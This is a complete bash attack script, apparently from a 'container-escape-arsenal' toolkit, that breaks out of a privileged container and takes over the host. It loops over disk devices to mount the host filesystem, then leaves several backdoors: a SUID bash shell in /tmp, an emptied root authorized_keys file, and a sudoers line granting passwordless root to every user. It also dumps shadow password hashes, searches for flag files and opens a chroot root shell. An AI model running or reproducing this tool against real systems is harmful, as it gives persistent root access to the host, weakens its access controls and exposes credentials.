#!/bin/bash
# =============================================================================
# privileged_escape.sh - Privileged Container Escape
# container-escape-arsenal v1.0.0
# =============================================================================

echo "[*] Privileged Container Escape"

# Verify privileged
if [ ! -w /dev ]; then
    echo "[-] Container is NOT privileged"
    echo "[!] Try: docker_socket_escape.sh or cgroup_escape.sh"
    exit 1
fi
echo "[+] Privileged container confirmed!"

# Mount host filesystem
mkdir -p /mnt/host
MOUNTED=0

for dev in sda vda xvda nvme0n1 hda sdb vdb; do
    for part in "" 1 2 3 4; do
        if mount /dev/${dev}${part} /mnt/host 2>/dev/null; then
            if [ -f /mnt/host/etc/passwd ]; then
                echo "[+] Host mounted: /dev/${dev}${part} -> /mnt/host"
                MOUNTED=1
                break 2
            fi
            umount /mnt/host 2>/dev/null
        fi
    done
done

if [ "$MOUNTED" -eq 0 ]; then
    echo "[-] Could not auto-mount. Try manually:"
    echo "    ls /dev/sd* /dev/vd* /dev/nvme*"
    echo "    mount /dev/DEVICE /mnt/host"
    exit 1
fi

echo "[+] Host filesystem accessible at /mnt/host"
echo ""
echo "[*] Deploying backdoors..."

# 1. SUID shell
cp /bin/bash /mnt/host/tmp/.bash_suid 2>/dev/null
chmod 4777 /mnt/host/tmp/.bash_suid 2>/dev/null
echo "[+] SUID shell: /tmp/.bash_suid -p"

# 2. SSH key
mkdir -p /mnt/host/root/.ssh
chmod 700 /mnt/host/root/.ssh
echo "# Add your public key below:" > /mnt/host/root/.ssh/authorized_keys
chmod 600 /mnt/host/root/.ssh/authorized_keys
echo "[+] SSH key slot ready: /mnt/host/root/.ssh/authorized_keys"

# 3. Sudoers
echo "ALL ALL=(ALL) NOPASSWD: ALL" >> /mnt/host/etc/sudoers 2>/dev/null
echo "[+] Sudoers updated"

# 4. Shadow/passwd
echo "[*] Host shadow file:"
cat /mnt/host/etc/shadow 2>/dev/null | head -5

# 5. Flags
echo "[*] Searching for flags..."
find /mnt/host/root -name "*.txt" -type f 2>/dev/null
find /mnt/host -name "root.txt" -o -name "flag.txt" 2>/dev/null | head -5

# 6. Spawn chroot shell
echo ""
echo "[+] Spawning host root shell..."
chroot /mnt/host /bin/bash
